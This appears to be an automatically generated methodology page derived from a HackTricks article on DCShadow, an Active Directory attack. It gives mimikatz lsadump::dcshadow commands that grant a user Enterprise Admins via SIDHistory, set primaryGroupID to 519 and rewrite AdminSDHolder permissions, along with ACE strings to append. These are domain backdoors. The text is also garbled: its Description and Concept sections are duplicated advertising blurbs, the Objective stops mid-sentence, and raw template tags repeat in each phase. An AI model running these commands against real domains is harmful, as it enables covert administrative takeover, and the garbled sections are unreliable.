# DCShadow

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-66551345402E2920`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/dcshadow.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/dcshadow.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Objective

We need to append following ACEs with our user's SID at the end: On the domain object: (OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID) (OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID) (OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID) On the attacker computer object: (A;;WP;;;UserSID) On the target user object: (A;;WP;;;UserSID) On the Sites object in Configuration container: (A;CI;CCDC;;;UserSID) To get the current ACE of an object: (New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=loca l")).psbase.ObjectSecurity.sddl Notice that in this case you need to make several changes, not just one. So, in the mimikatz1 session (RPC server) use the parameter

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Using DCShadow to create backdoors
- Using DCShadow to create backdoors (command 2)
- Using DCShadow to create backdoors (command 3)

## Phases

### analysis: Using DCShadow to create backdoors

{% code title="Set Enterprise Admins in SIDHistory to a user" %} {% code title="Chage PrimaryGroupID (put user as member of Domain Administrators)" %} {% code title="Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)" %}

```bash
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

### analysis: Using DCShadow to create backdoors (command 2)

{% code title="Set Enterprise Admins in SIDHistory to a user" %} {% code title="Chage PrimaryGroupID (put user as member of Domain Administrators)" %} {% code title="Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)" %}

```bash
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

### analysis: Using DCShadow to create backdoors (command 3)

{% code title="Set Enterprise Admins in SIDHistory to a user" %} {% code title="Chage PrimaryGroupID (put user as member of Domain Administrators)" %} {% code title="Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)" %}

```bash
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.Objec tSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/dcshadow.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/dcshadow.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
